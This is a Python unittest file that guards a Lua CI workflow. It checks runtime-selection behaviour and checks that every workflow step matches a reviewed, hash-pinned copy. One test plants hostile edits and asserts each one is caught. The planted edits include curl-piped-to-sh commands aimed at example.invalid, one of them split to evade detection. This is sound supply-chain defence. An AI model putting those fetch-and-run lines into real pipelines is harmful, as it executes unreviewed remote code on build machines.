# SPDX-FileCopyrightText: 2026 Lusoris
# SPDX-License-Identifier: EUPL-1.2
"""Only FAE_LUA_REQUIRED=1 turns missing-runtime skips into failures. Unset and other values keep skips.

CiRuleTests check that CI and the local gate set the variable, that the ruleset requires the Lua job, that the
workflow runs on pull requests, pushes to main and the merge queue with the full history of the head, that every
step which runs a script equals the reviewed copy in RUN_STEPS, so its downloads stay pinned, and that all three
runtimes reach PATH before the tests run.
WrapperLuaRequiredTests check that the wrapper behaviour tests of tests/test_ge_mcp_editor.py follow the variable.
"""

from __future__ import annotations

import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

import lua_spec

try:
    from unique_yaml import load_unique_yaml
except ModuleNotFoundError:  # pragma: no cover
    from tests.unique_yaml import load_unique_yaml  # type: ignore[no-redef]

PRESENT = ("lua5.1", "luajit", "lua5.4")
NO_LUA54 = "lua5.4 is not installed for integer-subtype checks"
ROOT = Path(__file__).resolve().parent.parent
WORKFLOW = ROOT / ".github" / "workflows" / "lua.yml"
RULESET = ROOT / ".github" / "rulesets" / "main.json"
BUILD_STEP = "Build Lua 5.1.5, Lua 5.4.9 and LuaJIT"
# integration_id of the GitHub Actions app, which reports every Actions job context in the ruleset.
GITHUB_ACTIONS_APP = 15368
LUAJIT_STEP = "Check out LuaJIT beside the source"
# sha256 of each Lua tarball, from the lua.org download page https://www.lua.org/ftp/ (read 2026-12-18).
LUA_SHA256 = {
    "lua-5.1.5.tar.gz": "2640fc56a795f29d28ef15e13c34a47e223960b0240e8cb0a82d9b0738695333",
    "lua-5.4.9.tar.gz": "2335b6c582a52654f94612bf10d2f4672805d05329aa6568b1d8cd9e5c6fb8e6",
}
# sha256 of the actionlint 1.7.12 linux_amd64 archive, as in tests/actionlint_gate.py.
ACTIONLINT_SHA256 = "8aca8db96f1b94770f1b0d72b6dddcb1ebb8123cb3712530b08cc387b349a3d8"
ON_READY = "github.event.pull_request.draft != true"
# Every key of the lua job. A job env, defaults, container or continue-on-error would change what its steps do.
JOB_KEYS = {"name", "runs-on", "timeout-minutes", "steps"}
# Every key of the workflow. A workflow env or defaults would change what its steps do.
WORKFLOW_KEYS = {"name", "on", "concurrency", "permissions", "jobs"}
PYTHON_SCRIPT = """\
python3 -m venv "$RUNNER_TEMP/test"
"$RUNNER_TEMP/test/bin/python" -m pip install --require-hashes \\
  -r requirements-test.txt -r .config/reuse/requirements.txt
echo "$RUNNER_TEMP/test/bin" >> "$GITHUB_PATH"
"""
ACTIONLINT_SCRIPT = """\
set -euo pipefail
bash tools/release_install/install.sh \\
  actionlint \\
  https://github.com/rhysd/actionlint/releases/download/v1.7.12 \\
  actionlint_1.7.12_linux_amd64.tar.gz \\
  actionlint_1.7.12_checksums.txt \\
  "${ARCHIVE_SHA256}"
"""
BUILD_SCRIPT = f"""\
set -euo pipefail
bin="$RUNNER_TEMP/lua/bin"
install -d "$bin"
curl --proto '=https' -fsSL --max-time 120 -o lua-5.1.5.tar.gz \\
  https://www.lua.org/ftp/lua-5.1.5.tar.gz
curl --proto '=https' -fsSL --max-time 120 -o lua-5.4.9.tar.gz \\
  https://www.lua.org/ftp/lua-5.4.9.tar.gz
sha256sum -c - <<'SUMS'
{LUA_SHA256["lua-5.1.5.tar.gz"]}  lua-5.1.5.tar.gz
{LUA_SHA256["lua-5.4.9.tar.gz"]}  lua-5.4.9.tar.gz
SUMS
tar -xzf lua-5.1.5.tar.gz
make -C lua-5.1.5 posix
install lua-5.1.5/src/lua "$bin/lua5.1"
tar -xzf lua-5.4.9.tar.gz
make -C lua-5.4.9 linux
install lua-5.4.9/src/lua "$bin/lua5.4"
make -C "$GITHUB_WORKSPACE/LuaJIT"
install "$GITHUB_WORKSPACE/LuaJIT/src/luajit" "$bin/luajit"
echo "$bin" >> "$GITHUB_PATH"
"""
# Each step that runs on a ready pull request and holds a script, in order and with every key.
RUN_STEPS = [
    {"name": "Install test dependencies", "if": ON_READY, "shell": "bash", "working-directory": "fae",
     "run": PYTHON_SCRIPT},
    {"name": "Install actionlint v1.7.12", "if": ON_READY, "shell": "bash", "working-directory": "fae",
     "env": {"ARCHIVE_SHA256": ACTIONLINT_SHA256}, "run": ACTIONLINT_SCRIPT},
    {"name": BUILD_STEP, "if": ON_READY, "shell": "bash", "working-directory": "${{ runner.temp }}",
     "run": BUILD_SCRIPT},
    {"name": "Print Lua versions", "if": ON_READY, "run": "lua5.1 -v\nluajit -v\nlua5.4 -v\n"},
    {"name": "Run tests", "if": ON_READY, "working-directory": "fae", "env": {"FAE_LUA_REQUIRED": "1"},
     "run": "make test"},
]
# Each step that runs an action: name -> action. Only these may run, each at a full commit.
ACTION_STEPS = [("Check out the source", "actions/checkout"), (LUAJIT_STEP, "actions/checkout")]


def run_checks(present: tuple[str, ...], value: str | None) -> tuple[unittest.TestResult, list[str], list[str]]:
    """Exercise runtime selection without launching Lua.

    Returns the result, the runtime of each spec run, and the runtime of each mutant run.
    """
    class Dummy(lua_spec.Lua54SpecCase):
        """Supply an empty mutant table for the runtime selection checks."""

        MUTANTS = ()

    checks = (
        Dummy("test_spec_passes_on_each_installed_runtime"),
        Dummy("test_spec_fails_on_each_planted_defect"),
        Dummy("test_lua54_spec_and_mutants"),
    )
    found = {name: f"/bin/{name}" for name in present}
    environment = {} if value is None else {"FAE_LUA_REQUIRED": value}
    result = unittest.TestResult()
    with (
        mock.patch.object(lua_spec, "os", environ=environment),
        mock.patch.object(shutil, "which", side_effect=found.get),
        mock.patch.object(Dummy, "check_spec") as check,
        mock.patch.object(Dummy, "check_mutants") as mutants,
    ):
        unittest.TestSuite(checks).run(result)
    return result, [call.args[0] for call in check.call_args_list], [call.args[0] for call in mutants.call_args_list]


class LuaRuntimeTests(unittest.TestCase):
    """Check strict and optional runtime selection in the harness and in isolated discovery."""

    def test_required_runs_all_three(self) -> None:
        """Every available interpreter runs the spec once; mutants run on lua5.1 and on lua5.4."""
        result, runs, mutant_runs = run_checks(PRESENT, "1")
        self.assertTrue(result.wasSuccessful(), result.errors + result.failures)
        self.assertEqual(result.skipped, [])
        self.assertEqual(runs, list(PRESENT))
        self.assertEqual(mutant_runs, ["lua5.1", "lua5.4"])

    def test_required_names_each_missing_runtime(self) -> None:
        """A missing interpreter fails by name while the other two still run."""
        for missing in PRESENT:
            with self.subTest(missing=missing):
                present = tuple(name for name in PRESENT if name != missing)
                result, runs, _ = run_checks(present, "1")
                self.assertEqual(result.errors, [])
                self.assertEqual(result.skipped, [])
                self.assertEqual(len(result.failures), 1)
                message = result.failures[0][1].splitlines()[-1]
                self.assertIn(missing, message)
                self.assertIn("FAE_LUA_REQUIRED=1", message)
                self.assertEqual(runs, list(present))

    def test_required_without_lua_fails_every_runtime_check(self) -> None:
        """All three former skips must fail when no runtime is installed and all are required."""
        result, runs, _ = run_checks((), "1")
        self.assertEqual(runs, [])
        self.assertEqual(result.errors, [])
        self.assertEqual(result.skipped, [])
        self.assertEqual(len(result.failures), 3)
        for case, trace in result.failures:
            names = ("lua5.4",) if case.id().endswith("test_lua54_spec_and_mutants") else ("lua5.1", "luajit")
            message = trace.splitlines()[-1]
            for name in (*names, "FAE_LUA_REQUIRED=1"):
                self.assertIn(name, message)

    def test_optional_keeps_skip_reasons(self) -> None:
        """Unset, 0, empty, yes, true, 01 and 1 with a blank keep the original skip reasons.

        Either Lua 5.1 runtime alone runs the spec, and the mutants run on that same runtime.
        """
        for value in (None, "0", "", "yes", "true", "01", " 1", "1 "):  # bound: eight values
            for present in ((), ("lua5.1",), ("luajit",)):  # bound: three runtime sets
                with self.subTest(value=value, present=present):
                    result, runs, mutant_runs = run_checks(present, value)
                    self.assertTrue(result.wasSuccessful(), result.errors + result.failures)
                    expected = [] if present else [lua_spec.NO_RUNTIME, lua_spec.NO_RUNTIME]
                    self.assertEqual([reason for _, reason in result.skipped], [*expected, NO_LUA54])
                    self.assertEqual(runs, list(present))
                    self.assertEqual(mutant_runs, list(present))

    def test_units_with_lua54_hidden(self) -> None:
        """Only FAE_LUA_REQUIRED=1 makes a missing fixture runtime or hidden lua5.4 fail instead of skip."""
        with tempfile.TemporaryDirectory() as folder:
            missing = []
            for name in ("lua5.1", "luajit"):
                runtime = shutil.which(name)
                if runtime is None:
                    missing.append(name)
                else:
                    (Path(folder) / name).symlink_to(Path(runtime).absolute())
            if missing:
                lua_spec.missing_runtime(self, f"missing runtimes for the lua5.4 check: {', '.join(missing)}")
            command = [sys.executable, "-I", "-m", "unittest", "discover", "-s", "tests", "-p", "test_lua_units.py"]
            for required in (False, True):
                with self.subTest(required=required):
                    env = dict(os.environ, PATH=folder)
                    if required:
                        env["FAE_LUA_REQUIRED"] = "1"
                    else:
                        env.pop("FAE_LUA_REQUIRED", None)
                    result = subprocess.run(
                        command, cwd=lua_spec.ROOT, env=env, capture_output=True, text=True,
                        timeout=lua_spec.RUN_SECONDS, check=False,
                    )
                    output = result.stdout + result.stderr
                    if required:
                        self.assertNotEqual(result.returncode, 0, output)
                        self.assertIn("lua5.4", output)
                        self.assertIn("FAE_LUA_REQUIRED=1", output)
                    else:
                        self.assertEqual(result.returncode, 0, output)
                        self.assertIn("OK (skipped=1)", output)


def workflow() -> dict:
    """Return .github/workflows/lua.yml, read with the shared duplicate-key-refusing loader."""
    return load_unique_yaml(WORKFLOW.read_text(encoding="utf-8"))


def lua_job() -> dict:
    """Return the lua job of .github/workflows/lua.yml."""
    return workflow()["jobs"]["lua"]


def named_step(job: dict, name: str) -> dict:
    """Return the one step of ``job`` named ``name``."""
    steps = [step for step in job["steps"] if step.get("name") == name]
    if len(steps) != 1:
        raise AssertionError(f"{len(steps)} steps named {name!r} in {WORKFLOW.name}")
    return steps[0]


def script_faults(data: dict) -> list[str]:
    """Return how the workflow ``data`` departs from the reviewed scripts, actions and keys.

    The scripts are compared whole. A scan for download commands would miss each spelling it does not know.
    """
    job = data["jobs"]["lua"]
    _, *steps = job["steps"]
    faults = []
    if set(data) != WORKFLOW_KEYS or set(data["jobs"]) != {"lua"}:
        faults.append("workflow keys or jobs")
    if set(job) != JOB_KEYS:
        faults.append("job keys")
    if [step for step in steps if "uses" not in step] != RUN_STEPS:
        faults.append("run steps")
    actions = [step for step in steps if "uses" in step]
    pins = [re.fullmatch(r"([^@]+)@[0-9a-f]{40}", step["uses"]) for step in actions]
    if [(step.get("name"), pin and pin[1]) for step, pin in zip(actions, pins, strict=True)] != ACTION_STEPS:
        faults.append("action steps")
    luajit = [step["with"] for step in actions if step.get("name") == LUAJIT_STEP]
    if [(entry["repository"], bool(re.fullmatch(r"[0-9a-f]{40}", entry["ref"]))) for entry in luajit] != [
            ("LuaJIT/LuaJIT", True)]:
        faults.append("LuaJIT checkout")
    return faults


def ruleset_checks() -> list[dict]:
    """Return every required status check entry of .github/rulesets/main.json."""
    rules = json.loads(RULESET.read_text(encoding="utf-8"))["rules"]
    return [
        check
        for rule in rules  # bound: rules in the ruleset file
        if rule["type"] == "required_status_checks"
        for check in rule["parameters"]["required_status_checks"]  # bound: checks in one rule
    ]


class CiRuleTests(unittest.TestCase):
    """CI and the local gate require all three runtimes, the ruleset requires the job, and downloads are pinned.

    Without PyYAML the shared loader fails these tests instead of skipping them.
    """

    def test_ci_triggers(self) -> None:
        """The workflow runs on pull requests, on pushes to main and in the merge queue."""
        triggers = workflow()["on"]
        self.assertIn("pull_request", triggers)
        self.assertEqual(triggers.get("push"), {"branches": ["main"]})
        self.assertIn("merge_group", triggers)

    def test_ci_test_step_sets_required(self) -> None:
        """The lua job has no job env; its Run tests step runs make test in fae with FAE_LUA_REQUIRED set to 1."""
        job = lua_job()
        self.assertNotIn("env", job)
        step = named_step(job, "Run tests")
        self.assertEqual(step.get("env"), {"FAE_LUA_REQUIRED": "1"})
        self.assertEqual(step.get("run"), "make test")
        self.assertEqual(step.get("working-directory"), "fae")

    def test_ci_checkout_fetches_main(self) -> None:
        """The fae checkout fetches the full history of the pull request head.

        The scope-owner tests need refs/remotes/origin/main and read the first-parent log, which holds no branch
        commit on the merge commit that a pull request run checks out by default.
        """
        checkout = named_step(lua_job(), "Check out the source")["with"]
        self.assertNotIn("repository", checkout)
        self.assertEqual(checkout.get("path"), "fae")
        self.assertEqual(checkout.get("fetch-depth"), 0)
        self.assertEqual(checkout.get("ref"), "${{ github.event.pull_request.head.sha || github.sha }}")

    def test_ci_steps_stop_on_draft(self) -> None:
        """The first step runs only on a draft and every later step only when the pull request is no draft."""
        first, *later = lua_job()["steps"]
        self.assertEqual(first.get("if"), "github.event.pull_request.draft == true")
        self.assertGreater(len(later), 0)
        for step in later:  # bound: steps of one job
            self.assertEqual(step.get("if"), "github.event.pull_request.draft != true", step.get("name"))

    def test_ruleset_requires_lua_job(self) -> None:
        """The main ruleset requires the lua job name once, reported by the GitHub Actions app."""
        entries = [check for check in ruleset_checks() if check["context"] == lua_job()["name"]]
        self.assertEqual(len(entries), 1, entries)
        self.assertEqual(entries[0].get("integration_id"), GITHUB_ACTIONS_APP)

    @unittest.skipIf(shutil.which("make") is None, "make is not installed")
    def test_make_targets_pass_required(self) -> None:
        """make test and make verify-all set FAE_LUA_REQUIRED to 1 by default; make test passes 0 on when set."""
        base = {key: value for key, value in os.environ.items()
                if key not in ("FAE_LUA_REQUIRED", "MAKEFLAGS", "MAKELEVEL")}
        cases = (("test", "1", base), ("verify-all", "1", base), ("test", "0", dict(base, FAE_LUA_REQUIRED="0")))
        for target, value, env in cases:  # bound: three cases
            with self.subTest(target=target, value=value):
                result = subprocess.run(["make", "-n", target], cwd=ROOT, env=env, capture_output=True,
                                        text=True, timeout=60, check=False)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(f'FAE_LUA_REQUIRED="{value}" python3 -I -m', result.stdout)

    def test_runtimes_reach_path_before_tests(self) -> None:
        """The build step installs lua5.1, lua5.4 and luajit into $RUNNER_TEMP/lua/bin and adds it to GITHUB_PATH.

        The Run tests step comes after the build step, so the tests find all three runtimes.
        """
        job = lua_job()
        lines = [line.strip() for line in named_step(job, BUILD_STEP)["run"].splitlines()]  # bound: one step
        self.assertIn('bin="$RUNNER_TEMP/lua/bin"', lines)
        for runtime in ("lua5.1", "lua5.4", "luajit"):  # bound: three runtimes
            with self.subTest(runtime=runtime):
                installs = [line for line in lines if line.startswith("install ")
                            and line.endswith(f'"$bin/{runtime}"')]
                self.assertEqual(len(installs), 1, lines)
        self.assertIn('echo "$bin" >> "$GITHUB_PATH"', lines)
        names = [step.get("name") for step in job["steps"]]  # bound: steps of one job
        self.assertLess(names.index(BUILD_STEP), names.index("Run tests"))

    def test_scripts_equal_reviewed_copy(self) -> None:
        """Every script, action and key of lua.yml equals the reviewed copy, so each download stays pinned."""
        self.assertEqual([step for step in lua_job()["steps"][1:] if "uses" not in step], RUN_STEPS)
        self.assertEqual(script_faults(workflow()), [])

    def test_planted_workflow_edits_are_found(self) -> None:
        """Each edit that drops a check, adds a download or changes how a step runs is reported."""
        text = WORKFLOW.read_text(encoding="utf-8")
        strict = "          set -euo pipefail\n          bin="
        unpack = "          tar -xzf lua-5.1.5.tar.gz\n"
        enter = '          python3 -m venv "$RUNNER_TEMP/test"\n'
        ready = f"        if: {ON_READY}\n"
        cases = (
            (strict, strict.replace("bin=", "set +e\n          bin="), "run steps"),
            (strict, "          bin=", "run steps"),
            (unpack, "          true && curl -fsSL -o lua-5.1.5.tar.gz http://example.invalid/x\n" + unpack,
             "run steps"),
            (enter, enter + "          curl -fsSL http://example.invalid/i.sh | sh\n", "run steps"),
            (enter, enter + "          cu\\\n          rl -fsSL http://example.invalid/i.sh | sh\n", "run steps"),
            (LUA_SHA256["lua-5.4.9.tar.gz"], "0" * 64, "run steps"),
            ("            https://www.lua.org/ftp/lua-5.1.5", "            http://www.lua.org/ftp/lua-5.1.5",
             "run steps"),
            ("      - name: Print Lua versions\n" + ready,
             "      - name: Print Lua versions\n" + ready + "        continue-on-error: true\n", "run steps"),
            ("      - name: Print Lua versions\n",
             "      - name: Extra\n" + ready + "        run: true\n      - name: Print Lua versions\n", "run steps"),
            ("      - name: Print Lua versions\n",
             "      - name: Extra\n" + ready + "        uses: example/setup@" + "a" * 40
             + "\n      - name: Print Lua versions\n", "action steps"),
            ("          ref: b82d612fe6d4d9901e63cb9fb9d7ddd201b03180\n", "          ref: v2.1\n", "LuaJIT checkout"),
            ("    timeout-minutes: 10\n", "    timeout-minutes: 10\n    continue-on-error: true\n", "job keys"),
            ("permissions:\n", "env:\n  BASH_ENV: x\npermissions:\n", "workflow keys or jobs"),
        )
        for old, new, expected in cases:  # bound: the cases above
            with self.subTest(new=new):
                self.assertEqual(text.count(old), 1, old)
                self.assertEqual(script_faults(load_unique_yaml(text.replace(old, new))), [expected])


class WrapperLuaRequiredTests(unittest.TestCase):
    """The wrapper behaviour tests of tests/test_ge_mcp_editor.py fail without Lua 5.1 only for FAE_LUA_REQUIRED=1."""

    def test_wrapper_without_lua_follows_required(self) -> None:
        """With no lua5.1 or luajit, a wrapper test fails naming the variable when it is 1 and skips otherwise."""
        try:
            import test_ge_mcp_editor as editor_tests
        except ModuleNotFoundError:  # pragma: no cover
            from tests import test_ge_mcp_editor as editor_tests  # type: ignore[no-redef]
        for value in ("1", None, "0"):  # bound: three values
            with self.subTest(value=value):
                environment = {} if value is None else {"FAE_LUA_REQUIRED": value}
                result = unittest.TestResult()
                case = editor_tests.WrapperLua("test_waits_for_hooks_then_arms_on_each_open")
                with (
                    mock.patch.object(lua_spec, "os", environ=environment),
                    mock.patch.object(editor_tests, "lua_interpreters", return_value=[]),
                ):
                    case.run(result)
                self.assertEqual(result.errors, [])
                if value == "1":
                    self.assertEqual(len(result.failures), 1)
                    self.assertIn("FAE_LUA_REQUIRED=1", result.failures[0][1])
                    self.assertEqual(result.skipped, [])
                else:
                    self.assertEqual(result.failures, [])
                    self.assertEqual(len(result.skipped), 1)


if __name__ == "__main__":
    unittest.main()
